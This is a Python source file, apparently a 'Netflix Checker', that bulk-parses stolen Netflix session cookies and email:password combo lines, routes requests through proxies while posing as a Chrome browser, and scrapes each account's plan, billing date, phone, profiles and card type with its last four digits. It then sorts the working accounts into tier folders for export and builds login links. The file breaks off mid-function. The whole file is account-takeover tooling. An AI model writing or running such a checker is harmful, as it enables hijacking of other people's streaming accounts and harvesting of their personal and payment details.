"""checker.py — Netflix Checker v8.2: tier-folder ZIP export, flags, PC/TV/MOB links."""

import contextlib
import io
import json
import os
import re
import sqlite3
import threading
import time
import zipfile
from collections import defaultdict
from dataclasses import dataclass, field
from datetime import datetime
from typing import Optional
from urllib.parse import quote

try:
    from curl_cffi import requests as cffi_requests
    HAS_CURL = True
except ImportError:
    cffi_requests = None
    HAS_CURL = False

import requests
from requests.adapters import HTTPAdapter
import urllib3

from proxy import ProxyPool, parse_proxy

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

NETFLIX_URL = "https://www.netflix.com/account/membership"
NETFLIX_ACCOUNT_URL = "https://www.netflix.com/account"
NETFLIX_YOUR_ACCOUNT_URL = "https://www.netflix.com/youraccount"
NFT_URL_IOS = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"
NFT_URL_ANDROID = "https://android13.prod.ftl.netflix.com/graphql"

CONNECT_TIMEOUT = 10
READ_TIMEOUT = 20
DEFAULT_RETRIES = 3
_DB_LOCK = threading.Lock()

BROWSER_HEADERS = {
    "User-Agent": (
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
        "AppleWebKit/537.36 (KHTML, like Gecko) "
        "Chrome/124.0.0.0 Safari/537.36"
    ),
    "Accept": (
        "text/html,application/xhtml+xml,application/xml;q=0.9,"
        "image/avif,image/webp,*/*;q=0.8"
    ),
    "Accept-Language": "en-US,en;q=0.9",
    "Accept-Encoding": "gzip, deflate, br",
    "Upgrade-Insecure-Requests": "1",
    "Sec-Fetch-Dest": "document",
    "Sec-Fetch-Mode": "navigate",
    "Sec-Fetch-Site": "none",
    "Cache-Control": "max-age=0",
    "Connection": "keep-alive",
}

QUALITY_MAP = {
    "UHD": "4K+HDR", "ULTRA_HD": "4K+HDR", "HD": "1080p",
    "HIGH": "1080p", "MEDIUM": "720p", "SD": "480p", "LOW": "480p",
}

PLAN_MAP = {
    "standard with ads": {"name": "Standard with Ads", "quality": "1080p", "streams": 2},
    "standard": {"name": "Standard", "quality": "1080p", "streams": 2},
    "basic": {"name": "Basic", "quality": "480p", "streams": 1},
    "mobile": {"name": "Mobile", "quality": "480p", "streams": 1},
    "premium": {"name": "Premium", "quality": "4K+HDR", "streams": 4},
}

GQL_PLAN_ID_MAP = {
    "4000": {"name": "Mobile", "quality": "480p", "streams": 1},
    "4001": {"name": "Basic", "quality": "480p", "streams": 1},
    "4002": {"name": "Standard", "quality": "1080p", "streams": 2},
    "4003": {"name": "Premium", "quality": "4K+HDR", "streams": 4},
}

LOCALIZED_PLAN_MAP = {
    "temel": "basic", "basico": "basic", "básico": "basic", "basique": "basic",
    "einfach": "basic", "basis": "basic", "essenziale": "basic",
    "ベーシック": "basic", "基础": "basic", "기본": "basic",
    "базовый": "basic", "أساسي": "basic",
    "standart": "standard", "padrão": "standard", "padrao": "standard",
    "estándar": "standard", "estandar": "standard",
    "standard mit werbung": "standard with ads",
    "con anuncios": "standard with ads",
    "avec publicités": "standard with ads",
    "reklamlı standart": "standard with ads",
    "스탠다드": "standard", "スタンダード": "standard", "标准": "standard",
    "prémium": "premium", "premium plus": "premium",
    "मोबाइल": "mobile",
    "बेसिक": "basic",
    "स्टैंडर्ड": "standard",
    "स्टैंडार्ड": "standard",
    "प्रीमियम": "premium",
    "विज्ञापन के साथ स्टैंडार्ड": "standard with ads",
    "विज्ञापनों के साथ स्टैंडार्ड": "standard with ads",
    "essentiel": "basic",
    "móvil": "mobile",
    "movil": "mobile",
}

_BAD_PLAN_NAMES = {
    "खरीदें", "buy", "subscribe", "upgrade", "cancel", "renew",
    "change plan", "get started", "sign up", "join now", "resume",
    "अपग्रेड करें", "खरीदना", "सदस्यता लें", "नवीनीकरण करें",
    "reiniciar", "cambiar plan", "comprar", "assinar", "mudar plano",
}

_SESSION_KEYS = {"NetflixId", "SecureNetflixId", "nfvdid", "gsid"}

COUNTRY_NAMES = {
    "AD": "Andorra", "AE": "United Arab Emirates", "AF": "Afghanistan",
    "AG": "Antigua and Barbuda", "AI": "Anguilla", "AL": "Albania",
    "AM": "Armenia", "AO": "Angola", "AQ": "Antarctica",
    "AR": "Argentina", "AS": "American Samoa", "AT": "Austria",
    "AU": "Australia", "AW": "Aruba", "AX": "Åland Islands",
    "AZ": "Azerbaijan", "BA": "Bosnia and Herzegovina", "BB": "Barbados",
    "BD": "Bangladesh", "BE": "Belgium", "BF": "Burkina Faso",
    "BG": "Bulgaria", "BH": "Bahrain", "BI": "Burundi", "BJ": "Benin",
    "BL": "Saint Barthélemy", "BM": "Bermuda", "BN": "Brunei",
    "BO": "Bolivia", "BQ": "Caribbean Netherlands", "BR": "Brazil",
    "BS": "Bahamas", "BT": "Bhutan", "BV": "Bouvet Island",
    "BW": "Botswana", "BY": "Belarus", "BZ": "Belize", "CA": "Canada",
    "CC": "Cocos Islands", "CD": "DR Congo", "CF": "Central African Republic",
    "CG": "Congo", "CH": "Switzerland", "CI": "Côte d'Ivoire",
    "CK": "Cook Islands", "CL": "Chile", "CM": "Cameroon", "CN": "China",
    "CO": "Colombia", "CR": "Costa Rica", "CU": "Cuba", "CV": "Cabo Verde",
    "CW": "Curaçao", "CX": "Christmas Island", "CY": "Cyprus",
    "CZ": "Czechia", "DE": "Germany", "DJ": "Djibouti", "DK": "Denmark",
    "DM": "Dominica", "DO": "Dominican Republic", "DZ": "Algeria",
    "EC": "Ecuador", "EE": "Estonia", "EG": "Egypt",
    "EH": "Western Sahara", "ER": "Eritrea", "ES": "Spain",
    "ET": "Ethiopia", "FI": "Finland", "FJ": "Fiji",
    "FK": "Falkland Islands", "FM": "Micronesia", "FO": "Faroe Islands",
    "FR": "France", "GA": "Gabon", "GB": "United Kingdom",
    "GD": "Grenada", "GE": "Georgia", "GF": "French Guiana",
    "GG": "Guernsey", "GH": "Ghana", "GI": "Gibraltar",
    "GL": "Greenland", "GM": "Gambia", "GN": "Guinea",
    "GP": "Guadeloupe", "GQ": "Equatorial Guinea", "GR": "Greece",
    "GS": "South Georgia", "GT": "Guatemala", "GU": "Guam",
    "GW": "Guinea-Bissau", "GY": "Guyana", "HK": "Hong Kong",
    "HM": "Heard & McDonald Islands", "HN": "Honduras", "HR": "Croatia",
    "HT": "Haiti", "HU": "Hungary", "ID": "Indonesia", "IE": "Ireland",
    "IL": "Israel", "IM": "Isle of Man", "IN": "India",
    "IO": "British Indian Ocean Territory", "IQ": "Iraq", "IR": "Iran",
    "IS": "Iceland", "IT": "Italy", "JE": "Jersey", "JM": "Jamaica",
    "JO": "Jordan", "JP": "Japan", "KE": "Kenya", "KG": "Kyrgyzstan",
    "KH": "Cambodia", "KI": "Kiribati", "KM": "Comoros",
    "KN": "Saint Kitts and Nevis", "KP": "North Korea",
    "KR": "South Korea", "KW": "Kuwait", "KY": "Cayman Islands",
    "KZ": "Kazakhstan", "LA": "Laos", "LB": "Lebanon",
    "LC": "Saint Lucia", "LI": "Liechtenstein", "LK": "Sri Lanka",
    "LR": "Liberia", "LS": "Lesotho", "LT": "Lithuania",
    "LU": "Luxembourg", "LV": "Latvia", "LY": "Libya", "MA": "Morocco",
    "MC": "Monaco", "MD": "Moldova", "ME": "Montenegro",
    "MF": "Saint Martin", "MG": "Madagascar", "MH": "Marshall Islands",
    "MK": "North Macedonia", "ML": "Mali", "MM": "Myanmar",
    "MN": "Mongolia", "MO": "Macao", "MP": "Northern Mariana Islands",
    "MQ": "Martinique", "MR": "Mauritania", "MS": "Montserrat",
    "MT": "Malta", "MU": "Mauritius", "MV": "Maldives", "MW": "Malawi",
    "MX": "Mexico", "MY": "Malaysia", "MZ": "Mozambique",
    "NA": "Namibia", "NC": "New Caledonia", "NE": "Niger",
    "NF": "Norfolk Island", "NG": "Nigeria", "NI": "Nicaragua",
    "NL": "Netherlands", "NO": "Norway", "NP": "Nepal", "NR": "Nauru",
    "NU": "Niue", "NZ": "New Zealand", "OM": "Oman", "PA": "Panama",
    "PE": "Peru", "PF": "French Polynesia", "PG": "Papua New Guinea",
    "PH": "Philippines", "PK": "Pakistan", "PL": "Poland",
    "PM": "Saint Pierre and Miquelon", "PN": "Pitcairn Islands",
    "PR": "Puerto Rico", "PS": "Palestine", "PT": "Portugal",
    "PW": "Palau", "PY": "Paraguay", "QA": "Qatar", "RE": "Réunion",
    "RO": "Romania", "RS": "Serbia", "RU": "Russia", "RW": "Rwanda",
    "SA": "Saudi Arabia", "SB": "Solomon Islands", "SC": "Seychelles",
    "SD": "Sudan", "SE": "Sweden", "SG": "Singapore",
    "SH": "Saint Helena", "SI": "Slovenia",
    "SJ": "Svalbard and Jan Mayen", "SK": "Slovakia",
    "SL": "Sierra Leone", "SM": "San Marino", "SN": "Senegal",
    "SO": "Somalia", "SR": "Suriname", "SS": "South Sudan",
    "ST": "São Tomé and Príncipe", "SV": "El Salvador",
    "SX": "Sint Maarten", "SY": "Syria", "SZ": "Eswatini",
    "TC": "Turks and Caicos Islands", "TD": "Chad",
    "TF": "French Southern Territories", "TG": "Togo",
    "TH": "Thailand", "TJ": "Tajikistan", "TK": "Tokelau",
    "TL": "Timor-Leste", "TM": "Turkmenistan", "TN": "Tunisia",
    "TO": "Tonga", "TR": "Turkey", "TT": "Trinidad and Tobago",
    "TV": "Tuvalu", "TW": "Taiwan", "TZ": "Tanzania",
    "UA": "Ukraine", "UG": "Uganda",
    "UM": "U.S. Minor Outlying Islands", "US": "United States",
    "UY": "Uruguay", "UZ": "Uzbekistan", "VA": "Vatican City",
    "VC": "Saint Vincent and the Grenadines", "VE": "Venezuela",
    "VG": "British Virgin Islands", "VI": "U.S. Virgin Islands",
    "VN": "Vietnam", "VU": "Vanuatu", "WF": "Wallis and Futuna",
    "WS": "Samoa", "YE": "Yemen", "YT": "Mayotte",
    "ZA": "South Africa", "ZM": "Zambia", "ZW": "Zimbabwe",
}

_LOCALIZED_MONTHS = {
    "जनवरी": "January", "फ़रवरी": "February", "फरवरी": "February",
    "मार्च": "March", "अप्रैल": "April", "मई": "May",
    "जून": "June", "जुलाई": "July", "अगस्त": "August",
    "सितंबर": "September", "सितम्बर": "September",
    "अक्टूबर": "October", "नवंबर": "November", "नवम्बर": "November",
    "दिसंबर": "December", "दिसम्बर": "December",
    "enero": "January", "febrero": "February", "marzo": "March",
    "abril": "April", "mayo": "May", "junio": "June",
    "julio": "July", "agosto": "August", "septiembre": "September",
    "octubre": "October", "noviembre": "November", "diciembre": "December",
    "janeiro": "January", "fevereiro": "February", "março": "March",
    "maio": "May", "junho": "June", "julho": "July",
    "setembro": "September", "outubro": "October", "novembro": "November",
    "dezembro": "December",
    "janvier": "January", "février": "February", "mars": "March",
    "avril": "April", "mai": "May", "juin": "June",
    "juillet": "July", "août": "August", "septembre": "September",
    "octobre": "October", "novembre": "November", "décembre": "December",
    "januar": "January", "februar": "February", "märz": "March",
    "juni": "June", "juli": "July", "oktober": "October",
    "dezember": "December",
}

_TIER_FOLDER = {
    "ULTRA_PREMIUM": "ULTRA PREMIUM",
    "PREMIUM": "PREMIUM",
    "STANDARD": "STANDARD",
    "BASIC": "BASIC",
    "OTHER": "OTHER",
}


def country_flag(cc: str) -> str:
    cc = (cc or "").strip().upper()
    if len(cc) != 2 or not cc.isalpha() or cc == "XX":
        return "🏳️"
    return (
        chr(0x1F1E6 + ord(cc[0]) - 65)
        + chr(0x1F1E6 + ord(cc[1]) - 65)
    )


def country_label(cc: str, name: str = "") -> str:
    cc = (cc or "XX").strip().upper()
    flag = country_flag(cc)
    cname = name or COUNTRY_NAMES.get(cc, cc)
    if cname and cname != cc:
        return f"{flag} {cc} - {cname}"
    return f"{flag} {cc}"


def _normalize_plan_name(
    name: str,
    quality: str = "",
    max_streams: str = "",
    extra_members: int = 0,
) -> str:
    raw = (name or "").strip()
    low = raw.lower()
    if raw in _BAD_PLAN_NAMES or low in _BAD_PLAN_NAMES:
        raw = ""
        low = ""
    if low:
        if low in LOCALIZED_PLAN_MAP:
            key = LOCALIZED_PLAN_MAP[low]
            for pk, info in PLAN_MAP.items():
                if pk == key or info["name"].lower() == key:
                    return info["name"]
        if "premium" in low or "प्रीमियम" in low or "prémium" in low:
            return "Premium"
        if (
            "standard" in low
            or "स्टैंडर्ड" in low
            or "स्टैंडार्ड" in low
            or "estándar" in low
            or "estandar" in low
            or "padrão" in low
            or "padrao" in low
            or "standart" in low
        ):
            if any(x in low for x in ("ads", "विज्ञापन", "anuncios", "publicités", "reklamlı")):
                return "Standard with Ads"
            return "Standard"
        if (
            "basic" in low
            or "बेसिक" in low
            or "essentiel" in low
            or "básico" in low
            or "basico" in low
            or "temel" in low
        ):
            return "Basic"
        if "mobile" in low or "मोबाइल" in low or "móvil" in low or "movil" in low:
            return "Mobile"
    q = (quality or "").upper()
    if "4K" in q or "UHD" in q or (max_streams and str(max_streams) == "4"):
        return "Premium"
    if "1080" in q or (max_streams and str(max_streams) == "2"):
        return "Standard"
    if "480" in q or (max_streams and str(max_streams) == "1"):
        return "Basic"
    return "Unknown"


@dataclass
class CheckResult:
    status: str = "ERROR"
    msg: str = ""
    email: str = "N/A"
    owner_name: str = "N/A"
    plan: str = "UNKNOWN"
    tier: str = "OTHER"
    country_code: str = "XX"
    country_name: str = "Unknown"
    next_billing: str = "N/A"
    phone: str = "N/A"
    price: str = "N/A"
    card_display: str = "N/A"
    profiles: int = 0
    profile_names: str = "N/A"
    profile_name: str = "N/A"
    member_since: str = "N/A"
    video_quality: str = "N/A"
    screens: str = "N/A"
    member_status: str = "N/A"
    login_url: str = "N/A"
    pc_url: str = "N/A"
    phone_url: str = "N/A"
    nftoken: str = "N/A"
    cookie: str = ""
    proxy_used: str = ""
    attempts: int = 1
    extra_members: int = 0
    verified: str = "false"
    issues: list = field(default_factory=list)


# ===== Parsing engine =====

def _decode_js_hex(s: str) -> str:
    if not s:
        return s
    s = re.sub(r"\\x([0-9a-fA-F]{2})", lambda m: chr(int(m.group(1), 16)), s)
    s = re.sub(r"\\u([0-9a-fA-F]{4})", lambda m: chr(int(m.group(1), 16)), s)
    return s.replace("\\/", "/")


def _clean_price(s: str) -> str:
    if not s:
        return s
    if "\\u" in s or "\\U" in s:
        try:
            s = s.encode("ascii").decode("unicode_escape")
        except Exception:
            pass
    return s.replace("\u00a0", " ").replace("\xa0", " ").strip()


def _parse_date(val) -> str:
    if not val:
        return ""
    s = str(val).strip().rstrip("Z")
    s = _decode_js_hex(s).replace("&nbsp;", " ").strip()
    for loc, eng in _LOCALIZED_MONTHS.items():
        if loc in s:
            s = re.sub(re.escape(loc), eng, s, flags=re.IGNORECASE)
    m = re.match(r"^(\d{4})-(\d{2})-(\d{2})", s)
    if m:
        try:
            return datetime(
                int(m.group(1)), int(m.group(2)), int(m.group(3))
            ).strftime("%B %d, %Y")
        except Exception:
            pass
    if re.match(r"^\d+$", s):
        ts = int(s)
        try:
            if ts > 9_999_999_999:
                ts = ts / 1000
            return datetime.utcfromtimestamp(ts).strftime("%B %d, %Y")
        except Exception:
            pass
    for fmt in ("%B %d, %Y", "%B %Y", "%b %d, %Y", "%b %Y"):
        try:
            dt = datetime.strptime(s, fmt)
            return dt.strftime("%B %d, %Y") if "%d" in fmt else dt.strftime("%B %Y")
        except Exception:
            pass
    return s


def _brace_extract(html_text: str, start_pos: int):
    if start_pos < 0 or start_pos >= len(html_text):
        return None
    raw = _decode_js_hex(html_text[start_pos:start_pos + 300000])
    depth = 0
    in_str = False
    esc = False
    for i, c in enumerate(raw):
        if esc:
            esc = False
        elif c == "\\" and in_str:
            esc = True
        elif c == '"':
            in_str = not in_str
        elif not in_str:
            if c in "{[":
                depth += 1
            elif c in "]}":
                depth -= 1
                if depth == 0:
                    try:
                        return json.loads(raw[:i + 1])
                    except Exception:
                        return None
    return None


def _falcon_val(field_obj):
    return field_obj.get("value") if isinstance(field_obj, dict) else field_obj


def _deep_find(obj, keys, default=None):
    if isinstance(obj, dict):
        for k in keys:
            if k in obj and obj[k] not in (None, ""):
                val = obj[k]
                if isinstance(val, dict) and "value" in val:
                    return val.get("value")
                return val
        for v in obj.values():
            res = _deep_find(v, keys)
            if res is not None:
                return res
    elif isinstance(obj, list):
        for item in obj:
            res = _deep_find(item, keys)
            if res is not None:
                return res
    return default


def _deep_find_dict(obj, required_keys):
    if isinstance(obj, dict):
        if any(k in obj for k in required_keys):
            return obj
        for v in obj.values():
            res = _deep_find_dict(v, required_keys)
            if res:
                return res
    elif isinstance(obj, list):
        for item in obj:
            res = _deep_find_dict(item, required_keys)
            if res:
                return res
    return None


def _extract_reactcontext(html_text: str) -> dict:
    for anchor in ("netflix.reactContext = {", "netflix.reactContext={"):
        pos = html_text.find(anchor)
        if pos == -1:
            continue
        brace_pos = html_text.find("{", pos)
        if brace_pos == -1:
            continue
        obj = _brace_extract(html_text, brace_pos)
        if isinstance(obj, dict):
            return obj
    return {}


def _extract_userinfo(html_text: str, react_ctx: dict) -> dict:
    models = react_ctx.get("models") if isinstance(react_ctx, dict) else None
    if isinstance(models, dict):
        ui = models.get("userInfo") or {}
        if isinstance(ui, dict) and isinstance(ui.get("data"), dict):
            return ui["data"]
    m = re.search(r'"userInfo"\s*:\s*\{[^{]*"data"\s*:\s*(\{)', html_text)
    if m:
        obj = _brace_extract(html_text, m.start(1))
        if isinstance(obj, dict):
            return obj
    return {}


def _extract_member_plan(html_text: str, react_ctx: dict) -> dict:
    result = {}
    fields = None

    models = react_ctx.get("models") if isinstance(react_ctx, dict) else None
    if isinstance(models, dict):
        cp = models.get("currentPlan") or {}
        if isinstance(cp, dict):
            if isinstance(cp.get("fields"), dict):
                fields = cp["fields"]
            elif isinstance(cp.get("data"), dict) and isinstance(cp["data"].get("fields"), dict):
                fields = cp["data"]["fields"]

    if not fields:
        m = re.search(
            r'"currentPlan"\s*:\s*\{[^{]*"fieldGroup"\s*:\s*"MemberPlan"\s*,\s*"fields"\s*:\s*(\{)',
            html_text,
        )
        if not m:
            m = re.search(r'"fieldGroup"\s*:\s*"MemberPlan"\s*,\s*"fields"\s*:\s*(\{)', html_text)
        if m:
            obj = _brace_extract(html_text, m.start(1))
            if isinstance(obj, dict):
                fields = obj

    if isinstance(fields, dict):
        fv = _falcon_val
        plan_name = fv(fields.get("planName")) or fv(fields.get("localizedPlanName"))
        raw_quality = fv(fields.get("videoQuality"))
        max_streams = fv(fields.get("maxStreams"))
        has_ads = fv(fields.get("hasAds"))
        next_billing_raw = fv(fields.get("nextBillingDate"))
        price_raw = fv(fields.get("planPrice")) or fv(fields.get("formattedPlanPrice"))
        is_on_hold = fv(fields.get("isOnHold"))
        num_extra = fv(fields.get("numExtraMembers"))

        if plan_name:
            result["plan_name"] = str(plan_name)
        if raw_quality:
            result["quality"] = QUALITY_MAP.get(str(raw_quality).upper(), str(raw_quality))
        if max_streams is not None:
            result["max_streams"] = str(max_streams)
        if has_ads is not None:
            result["has_ads"] = bool(has_ads)
        if next_billing_raw:
            result["next_billing"] = _parse_date(str(next_billing_raw))
        if price_raw:
            result["price"] = _clean_price(str(price_raw))
        if is_on_hold is not None:
            result["is_on_hold"] = bool(is_on_hold)
        if num_extra is not None:
            result["num_extra_members"] = int(num_extra) if str(num_extra).isdigit() else 0
    return result


def _extract_growth_hold(html_text: str) -> dict:
    result = {}
    m = re.search(r'"isUserOnHold"\s*:\s*(true|false)', html_text, re.IGNORECASE)
    if m:
        result["is_on_hold"] = m.group(1).lower() == "true"
    m = re.search(r'"serviceEndReason"\s*:\s*"([^"]+)"', html_text)
    if m:
        result["service_end_reason"] = m.group(1)
    return result


def _extract_growth_account(html_text: str, react_ctx: dict) -> dict:
    result = {}
    decoded = _decode_js_hex(html_text)

    m = re.search(r'"planId"\s*:\s*"(\d+)"', decoded)
    if m:
        result["plan_id"] = m.group(1)

    m = re.search(
        r'"currentPlan"\s*:\s*\{"__typename"\s*:\s*"GrowthCustomerPlanPackage".*?'
        r'"attributes"\s*:\s*\{"__typename"\s*:\s*"GrowthPlanAttributes"[^}]*\}\s*,\s*"name"\s*:\s*"([^"]+)"',
        decoded,
    )
    if m:
        result["plan_name"] = m.group(1)

    if not result.get("plan_id"):
        pid = _deep_find(react_ctx, ["planId"])
        if pid:
            result["plan_id"] = str(pid)
    if not result.get("plan_name"):
        pn = _deep_find(react_ctx, ["planName", "localizedPlanName"])
        if pn:
            result["plan_name"] = str(pn)

    if result.get("plan_name") and result["plan_name"].strip().lower() in _BAD_PLAN_NAMES:
        result.pop("plan_name", None)

    canonical = None
    if result.get("plan_id") and result["plan_id"] in GQL_PLAN_ID_MAP:
        canonical = GQL_PLAN_ID_MAP[result["plan_id"]]
    elif result.get("plan_name"):
        normalized = _normalize_plan_name(result["plan_name"])
        if normalized != "Unknown":
            for info in PLAN_MAP.values():
                if info["name"] == normalized:
                    canonical = info
                    break
    if canonical:
        result["canonical_plan"] = canonical

    m = re.search(
        r'"nextBillingDate"\s*:\s*\{"__typename"\s*:\s*"GrowthNextBillingDate"\s*,\s*"date"\s*:\s*"([^"]+)"',
        decoded,
    )
    if m:
        result["next_billing"] = _parse_date(m.group(1))
    else:
        nb = _deep_find(react_ctx, ["nextBillingDate", "billingDate"])
        if nb and isinstance(nb, str):
            result["next_billing"] = _parse_date(nb)

    m = re.search(r'"memberSince"\s*:\s*"(\d{4}-\d{2}-\d{2})"', decoded)
    if m:
        result["member_since"] = _parse_date(m.group(1))
    else:
        ms = _deep_find(react_ctx, ["memberSince"])
        if ms and isinstance(ms, str):
            result["member_since"] = _parse_date(ms)
    return result


def _extract_payment_info(html_text: str, react_ctx: dict) -> dict:
    result = {}
    decoded = _decode_js_hex(html_text)
    pm = None
    m = re.search(
        r'"paymentMethods"\s*:\s*\{"fieldType"\s*:\s*"Custom"\s*,\s*"value"\s*:\s*(\[)',
        decoded,
    )
    if not m:
        m = re.search(r'"paymentMethods"\s*:\s*\{[^[]*"value"\s*:\s*(\[)', decoded)
    if m:
        arr = _brace_extract(decoded, m.start(1))
        if isinstance(arr, list) and arr:
            first = arr[0]
            if isinstance(first, dict) and "value" in first and isinstance(first["value"], dict):
                pm = first["value"]
    if not pm:
        pm = _deep_find_dict(
            react_ctx,
            ["creditCardType", "cardLastFour", "paymentMethod", "partnerDisplayName"],
        )
    if isinstance(pm, dict):
        def fv(key):
            f = pm.get(key, {})
            return f.get("value") if isinstance(f, dict) else f

        partner = fv("partnerDisplayName")
        is_third = fv("thirdPartyBillingPartner")
        card_type = fv("creditCardType") or fv("paymentType")
        last_four = fv("cardLastFour") or fv("lastFourDigits") or fv("lastFour")
        alt_method = fv("paymentMethod")
        display_text = fv("displayText")
        result["is_third_party"] = bool(is_third)
        result["partner_name"] = str(partner) if partner else ""
        parts = []
        if partner and is_third:
            parts.append(str(partner))
            result["card_type"] = str(partner)
        elif card_type:
            ct = str(card_type)
            result["card_type"] = ct.upper() if len(ct) <= 10 else ct.title()
            parts.append(result["card_type"])
            if last_four:
                result["card_last4"] = str(last_four)
                parts.append(f"···· {last_four}")
        elif alt_method:
            method_str = str(alt_method).upper()
            result["card_type"] = method_str
            parts.append(method_str)
        elif display_text:
            parts.append(str(display_text))
        result["payment"] = " ".join(parts) if parts else ""
    return result


def _extract_profiles_list(html_text: str, react_ctx: dict):
    decoded = _decode_js_hex(html_text)
    names = []
    seen = set()
    for m in re.finditer(r'"profileName"\s*:\s*"([^"]{1,60})"', decoded):
        name = m.group(1).strip()
        if name and name not in seen:
            seen.add(name)
            names.append(name)

    def collect_profiles(obj):
        if isinstance(obj, dict):
            if "profileName" in obj and obj["profileName"]:
                n = str(obj["profileName"]).strip()
                if n and n not in seen:
                    seen.add(n)
                    names.append(n)
            for v in obj.values():
                collect_profiles(v)
        elif isinstance(obj, list):
            for item in obj:
                collect_profiles(item)

    collect_profiles(react_ctx)

    total_count = len(names)
    m = re.search(r'"profiles"\s*:\s*(\[)', decoded)
    if m:
        arr = _brace_extract(decoded, m.start(1))
        if isinstance(arr, list) and len(arr) > total_count:
            total_count = len(arr)
    return names, total_count


# ===== Cookie parsing =====

def parse_combo_line(line: str):
    line = line.strip()
    if not line or "|" not in line or "NetflixId" not in line:
        return None
    parts = [p.strip() for p in line.split("|")]
    result = {"cookies": {}}
    first = parts[0]
    if ":" in first:
        email, _, password = first.partition(":")
        result["email"] = email.strip()
        if password.strip():
            result["password"] = password.strip()
    for part in parts[1:]:
        if "=" not in part:
            continue
        key, _, value = part.partition("=")
        key = key.strip()
        value = value.strip()
        if key in ("NetflixId", "SecureNetflixId", "nfvdid"):
            result["cookies"][key] = value
    return result if result["cookies"].get("NetflixId") else None


def parse_json_cookies(text: str) -> dict:
    cookies = {}
    try:
        data = json.loads(text)
        if isinstance(data, list):
            for item in data:
                if isinstance(item, dict) and "name" in item and "value" in item:
                    cookies[item["name"]] = item["value"]
        elif isinstance(data, dict):
            inner = data.get("cookies")
            if isinstance(inner, list):
                for item in inner:
                    if isinstance(item, dict) and "name" in item and "value" in item:
                        cookies[item["name"]] = item["value"]
            elif isinstance(inner, dict):
                cookies.update(inner)
            if not cookies and isinstance(data.get("cookie"), str):
                cookies = parse_header_cookies(data["cookie"])
            if not cookies:
                cookies = data
    except Exception:
        pass
    return cookies


def parse_netscape_cookies(text: str) -> dict:
    cookies = {}
    for raw_line in text.splitlines():
        line = raw_line.strip()
        if not line or line.startswith("#"):
            continue
        parts = line.split("\t")
        if len(parts) < 7:
            sp = line.split()
            if len(sp) >= 7 and (
                "netflix" in sp[0].lower() or sp[0].startswith(".")
            ):
                parts = sp
        if len(parts) >= 7:
            name = parts[5].strip()
            value = parts[6].strip()
            if name and value:
                cookies[name] = value
    return cookies


def parse_header_cookies(text: str) -> dict:
    cookies = {}
    for part in text.split(";"):
        if "=" in part:
            name, _, value = part.partition("=")
            name = name.strip()
            if name and len(name) < 80 and "\n" not in name:
                cookies[name] = value.strip()
    return cookies


def auto_parse_cookies(text: str) -> dict:
    text = (text or "").strip()
    if not text:
        return {}
    if text.startswith("[") or text.startswith("{"):
        res = parse_json_cookies(text)
        if res:
            return res
    res = parse_netscape_cookies(text)
    if res:
        return res
    for line in text.splitlines():
        parsed = parse_combo_line(line)
        if parsed and parsed.get("cookies"):
            return parsed["cookies"]
    if "\n" in text:
        nl_cookies = {}
        for line in text.splitlines():
            line = line.strip()
            if "=" in line and "\t" not in line:
                name, _, value = line.partition("=")
                if name.strip() and len(name.strip()) < 80:
                    nl_cookies[name.strip()] = value.strip()
        if nl_cookies and any(k in nl_cookies for k in _SESSION_KEYS):
            return nl_cookies
    res = parse_header_cookies(text)
    if res:
        return res
    m = re.search(r'NetflixId["\s:=]+([^\s;"\',]{15,})', text)
    if m:
        return {"NetflixId": m.group(1)}
    return {}


def format_clean_cookie(cookie_text: str) -> str:
    c = auto_parse_cookies(cookie_text)
    if not c:
        return cookie_text.strip()
    priority = ["NetflixId", "SecureNetflixId", "nfvdid", "gsid"]
    ordered = []
    for k in priority:
        if k in c:
            ordered.append(f"{k}={c[k]}")
    for k, v in c.items():
        if k not in priority:
            ordered.append(f"{k}={v}")
    return "; ".join(ordered)


def format_netscape_cookie(cookie_text: str) -> str:
    c = auto_parse_cookies(cookie_text)
    if not c:
        return cookie_text.strip()
    exp = "9999999999"
    lines = ["# Netscape HTTP Cookie File"]
    for k, v in c.items():
        if k in _SESSION_KEYS or k in (
            "NetflixId", "SecureNetflixId", "nfvdid", "gsid"
        ):
            lines.append(f".netflix.com\tTRUE\t/\tTRUE\t{exp}\t{k}\t{v}")
    return "\n".join(lines)


def split_json_cookies(text: str) -> list:
    try:
        data = json.loads(text)
    except Exception:
        return [text]
    if not isinstance(data, list) or not data:
        return [text]
    if all(isinstance(x, dict) and "name" in x and "value" in x for x in data):
        return [text]
    if all(isinstance(x, dict) for x in data):
        out = []
        for obj in data:
            parts = [f"{k}={v}" for k, v in obj.items() if v]
            if parts and any("NetflixId" in p or "nfvdid" in p for p in parts):
                out.append("; ".join(parts))
        if out:
            return out
    if all(isinstance(x, list) for x in data):
        out = []
        for sub in data:
            if all(isinstance(i, dict) and "name" in i and "value" in i for i in sub):
                parts = [f"{i['name']}={i['value']}" for i in sub]
                if any("NetflixId" in p or "nfvdid" in p for p in parts):
                    out.append("; ".join(parts))
        if out:
            return out
    return [text]


def _block_to_cookie_string(block: str) -> str:
    c = auto_parse_cookies(block)
    if not c:
        return ""
    if not any(k in c for k in _SESSION_KEYS):
        return ""
    return format_clean_cookie(block)


def split_cookies_from_text(text: str) -> list:
    text = (text or "").strip()
    if not text:
        return []
    if text.startswith(("[", "{")):
        j = split_json_cookies(text)
        if j and (len(j) > 1 or j[0] != text):
            return [x for x in j if x]
    if parse_netscape_cookies(text):
        return [text]
    combos = [ln.strip() for ln in text.splitlines() if "|" in ln and "NetflixId" in ln]
    if len(combos) > 1:
        return combos
    if "\n\n" in text:
        blocks = [b.strip() for b in re.split(r"\n\s*\n+", text) if b.strip()]
        if len(blocks) > 1:
            out = []
            any_cookie = False
            for b in blocks:
                cb = _block_to_cookie_string(b)
                if cb:
                    any_cookie = True
                    out.append(cb)
                else:
                    out.append(b)
            if any_cookie:
                return out
    lines = [l.strip() for l in text.splitlines() if l.strip()]
    if len(lines) > 1:
        ck = [l for l in lines if "NetflixId" in l or "nfvdid" in l]
        if len(ck) > 1:
            return ck
    cb = _block_to_cookie_string(text)
    return [cb if cb else text]


def extract_all_cookies_from_text(text: str) -> list:
    text = (text or "").strip()
    if not text:
        return []
    try:
        j = split_json_cookies(text)
        if j and len(j) > 1:
            return [x for x in j if x]
    except Exception:
        pass
    return split_cookies_from_text(text)


# ===== Sessions =====

def _new_session():
    if HAS_CURL:
        sess = cffi_requests.Session(impersonate="chrome124")
    else:
        sess = requests.Session()
        sess.mount("https://", HTTPAdapter(pool_connections=8, pool_maxsize=8, max_retries=0))
